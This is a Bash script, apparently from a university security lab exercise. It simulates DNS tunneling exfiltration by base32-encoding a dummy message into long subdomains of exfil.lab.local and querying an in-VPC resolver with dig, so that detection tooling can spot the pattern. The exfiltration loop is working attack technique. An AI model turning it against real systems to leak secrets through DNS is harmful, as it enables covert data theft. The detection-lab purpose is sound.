#!/usr/bin/env bash
# =============================================================================
# G7 - DNS tunneling com dig (variante "realista")
# -----------------------------------------------------------------------------
# Usa o resolver AUTORIZADO da VPC (10.0.0.2). O resolver responde NXDOMAIN para
# os subdominios ficticios, mas o PADRAO de muitas consultas longas fica
# registrado. Serve para mostrar que, mesmo pelo resolver legitimo, o tunel
# gera um padrao detectavel (consultas longas / alto volume).
#
# Escopo: resolver 10.0.0.2 esta DENTRO da VPC. Nao aponte para resolvers
# publicos (8.8.8.8, 1.1.1.1 etc.) - isso sai do escopo e zera o trabalho.
# =============================================================================
set -u
HERE="$(cd "$(dirname "$0")" && pwd)"
# shellcheck source=/dev/null
[ -f "$HERE/env.sh" ] && source "$HERE/env.sh"

RESOLVER="${RESOLVER:-10.0.0.2}"
BASEDOMAIN="${BASEDOMAIN:-exfil.lab.local}"
COUNT="${1:-${DNS_COUNT:-200}}"
RATE="${2:-${DNS_RATE:-20}}"
MSG="segredo-do-grupo-g7-cesar-school-exfiltracao-detectavel"

sleep_int=$(awk "BEGIN{ if($RATE>0) print 1/$RATE; else print 0 }")

echo "[$(date '+%Y-%m-%d %H:%M:%S%z')] INICIO dns_tunnel_dig -> resolver $RESOLVER  ($COUNT consultas)"
for i in $(seq 1 "$COUNT"); do
  # codifica um pedaco "sensivel" em base32 e usa como subdominio longo
  chunk=$(printf '%s%04d' "$MSG" "$i" | base32 | tr -d '=' | tr 'A-Z' 'a-z' | head -c 40)
  qname="${chunk}.s${i}.${BASEDOMAIN}"
  dig +time=1 +tries=1 @"$RESOLVER" "$qname" A >/dev/null 2>&1
  [ "$sleep_int" != "0" ] && sleep "$sleep_int"
done
echo "[$(date '+%Y-%m-%d %H:%M:%S%z')] FIM dns_tunnel_dig: $COUNT consultas ao resolver $RESOLVER"
